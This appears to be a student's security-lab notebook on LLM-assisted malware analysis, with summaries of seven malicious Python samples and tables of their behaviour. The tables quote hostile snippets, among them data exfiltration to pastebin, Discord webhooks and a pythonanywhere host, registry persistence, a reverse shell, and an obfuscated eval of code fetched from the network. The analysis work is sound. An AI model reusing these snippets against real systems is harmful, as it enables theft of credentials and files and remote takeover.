**Labs Notebook Week 8**

[[_TOC_]]

## 08.1: Code Documentation and Analysis

### 2. Documentation generation

![](../assets/screenshots/labs8/8-1/doc1.png)

![](../assets/screenshots/labs8/8-1/doc2.png)

### 3. Code summarization

`src/p0.py`

From visual inspection, the two main operations are:

- writes env vars to file named `.env`
- makes a post request to `pastebin` API with the env vars

LLM Summarization:

![](../assets/screenshots/labs8/8-1/doc3.png)

`src/p1.py`

From visual inspection, it uses an entry in the Window's Registry to maintain persistence and steal information

LLM Summarization:

![](../assets/screenshots/labs8/8-1/doc4.png)

`src/p2.py`

From visual inspection, the purpose of this code is to make a locked in fullscreen lock for ransomware.

LLM Summarization:

![](../assets/screenshots/labs8/8-1/doc5-1.png)

![](../assets/screenshots/labs8/8-1/doc5-2.png)

`src/p3.py`

From visual inspection, the program responds to the `sysinfo` command.

LLM Summarization:

![](../assets/screenshots/labs8/8-1/doc6.png)

`src/p4.py`

From visual inspection, the types of data the program accesses are the ALLOWED filetypes (pdf, jpeg, png, etc)

And the mechanism for exfiltration is the `send_discord_message` function.

LLM Summarization:

![](../assets/screenshots/labs8/8-1/doc7.png)

`src/p5.py`

From visual inspection, the program acesses all Steam session files and the config directory. 

And the mechanism for exfiltration is done via an HTTP POST request to a previously retrieved URL.

LLM Summarization:

![](../assets/screenshots/labs8/8-1/doc8.png)

`src/p6.py`

From visual inspection, the function of this program is to act as a backdoor to compromise a system. It can execute the following types of payloads:

- File Downloads
- File Uploads
- Listing of Directories
- Command Execution
- Code Execution 
- Gathering of System Info

LLM Summarization:

![](../assets/screenshots/labs8/8-1/doc9.png)


### 5. Code classification

`src/p0.py`
| Behavior | code_snippet |
|---|---|
| data_exfiltration | python\nrequests.post(\"https://pastebin.com/api/api_post.php\", data={'content': env_vars})\n |
| file_creation | python\nwith open(\".env\", 'w') as f: f.write(env_vars)\n |
| process_launching | python\nProcess(target=monitor_env, daemon=True).start()\n |
| env_variable_access | python\nenv_vars = '\\n'.join(f\"{k}={v}\" for k, v in os.environ.items())\n |

`src/p1.py`
| Behavior | code_snippet |
|---|---|
| data_exfiltration | X |
| file_creation | python\ndef replicate():\n # ... (reads own code)\n hide_path = os.getenv('APPDATA') + '\\\\' + sys.argv[0]\n with open(hide_path, 'w', encoding='utf-8') as f:\n for line in virus_code:\n f.write(line)\n if line == 'FirstTime = True\\n':\n f.write('FirstTime = False\\n')\n\ndef add_to_registry():\n # ...\n key1 = winreg.HKEY_CURRENT_USER\n key_value1 =\"SOFTWARE\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run\"\n open_ =winreg.CreateKeyEx(key1,key_value1,0,winreg.KEY_WRITE)\n winreg.SetValueEx(open_,\"CLIPPER\",0,winreg.REG_SZ,address)\n open_.Close()\n |
| process_launching | ```python\n@staticmethod\ndef set_clipboard(text):\n logging.debug('Set clipboard')\n return subprocess.check_call('echo %s |
| env_variable_access | python\ndef add_to_registry():\n path = os.getenv('APPDATA')\n address = os.getenv('LOCALAPPDATA') + '\\\\Programs\\\\Python\\\\Launcher\\\\py.exe' + ' ' + '-i ' + '\"' + path + '\\\\' + file_name + '\"'\n\ndef replicate():\n path = os.getenv('APPDATA') + '\\\\'\n hide_path = os.getenv('APPDATA') + '\\\\' + sys.argv[0]\n |

`src/p2.py`
| Behavior | code_snippet |
|---|---|
| data_exfiltration | python\ndef SendData(decrypted): \n now = datetime.now()\n date = now.strftime(\"%d/%m/%Y %H:%M:%S\")\n\n data = f'[{digits}, {key}, \"{date}\", \"{decrypted}\"]'\n\n requests.post(url, data)\n |
| file_creation | X |
| process_launching | X |
| env_variable_access | X |

`src/p3.py`

| Behavior | code_snippet |
|---|---|
| data_exfiltration | client = socket(); client.connect((host, port)); client.send(get_system_info().encode()) |
| file_creation | X |
| process_launching | X |
| env_variable_access | locale_info = { 'preferred_encoding': locale.getpreferredencoding(), 'timezones': time.tzname } |

`src/p4.py`
| Behavior | code_snippet |
|---|---|
| data_exfiltration | response = requests.post(DISCORD_WEBHOOK_URL, json=data, headers=headers); response = requests.post(DISCORD_WEBHOOK_URL, files={"file": file}) |
| file_creation | X |
| process_launching | X |
| env_variable_access | X |

`src/p5.py`
| Behavior | code_snippet |
|---|---|
| data_exfiltration | hook = base64.b64decode(requests.get("https://mehmetaliii.pythonanywhere.com/webzuhurt").text).decode(); r = requests.post(hook, files=file) |
| file_creation | with zipfile.ZipFile(f"{os.environ['TEMP']}\\steam_session.zip",'w',zipfile.ZIP_DEFLATED) as zp; os.remove(f"{os.environ['TEMP']}\\steam_session.zip") |
| process_launching | X |
| env_variable_access | os.path.exists(os.environ["PROGRAMFILES(X86)"]+"\\steam"); f"{os.environ['TEMP']}\\steam_session.zip" |

`src/p6.py`
| Behavior | code_snippet |
|---|---|
| data_exfiltration | name = r.post(f"{URL}/connect", json=data, verify=False).json()["name"]; tasks = r.get(URL + "/tasks/" + name, verify=False); res = r.post(URL + "/finish/" + name, json=data, verify=False) |
| file_creation | with open(file_path, "wb") as f: f.write(r.get(URL+"download/"+task_name, verify=False).content); with open("/tmp/data.bak", "wb") as f: f.write(module_content) |
| process_launching | multiprocessing.Process(target=reverse_shell, args=(task["args"]["address"], task["args"]["port"])).start(); sp.call(["/bin/sh", "-i"]); sp.Popen(["python3", "/tmp/save_dat01"]) |
| env_variable_access | os.getuid() == 0; socket.gethostbyname(socket.gethostname()); sp.getoutput("whoami") |

### 7. Repository analysis via git

**File Analysis**

![](../assets/screenshots/labs8/8-7/repo1.png)

**Commit Analysis**

![](../assets/screenshots/labs8/8-7/repo2.png)

**Pull Request Analysis**

![](../assets/screenshots/labs8/8-7/repo3.png)

### 11. Python deobfuscation

![](../assets/screenshots/labs8/8-7/deob1.png)

![](../assets/screenshots/labs8/8-7/deob2.png)

![](../assets/screenshots/labs8/8-7/deob3.png)

![](../assets/screenshots/labs8/8-7/deob4.png)

![](../assets/screenshots/labs8/8-7/deob5.png)

**Manual Run of:**

```python
import requests
eval(requests.get('\x68\x74\x74\x70\x73\x3a\x2f\x2f\x70\x61\x73\x74\x65\x62\x69\x6e\x2e\x63\x6f\x6d\x2f\x72\x61\x77\x2f\x66\x38\x34\x64\x66\x77\x30\x6d').text)
```

![](../assets/screenshots/labs8/8-7/deob6.png)

**LLM Determination:**

![](../assets/screenshots/labs8/8-7/deob7.png)

**Correct?:** Yes, the manual execution shows this, is essentially correct. The `pastebin` URL returns `print("code from pastebin.com")` which is executed as the LLM states. The only thing it could have further done was check what the URL returns to give even more detail on the code tht would be executed.

**Social Engineering Version**

![](../assets/screenshots/labs8/8-7/deob8.png)

As can be seen, the social engineering did not really work as the LLM still gave he same answer (for the most part). So no, it did not change it's assesment.

**`bloat.py` Level**

![](../assets/screenshots/labs8/8-7/deob9.png)

![](../assets/screenshots/labs8/8-7/deob10.png)

![](../assets/screenshots/labs8/8-7/deob11.png)

### 14. Binary reverse-engineering

![](../assets/screenshots/labs8/8-8/re1.png)

![](../assets/screenshots/labs8/8-8/re2.png)

### 16. Binary reverse engineering with Ghidra

![](../assets/screenshots/labs8/8-8/re3.png)

![](../assets/screenshots/labs8/8-8/re4.png)

### 18. Binary analysis with radare2

![](../assets/screenshots/labs8/8-8/re5.png)

![](../assets/screenshots/labs8/8-8/re6.png)







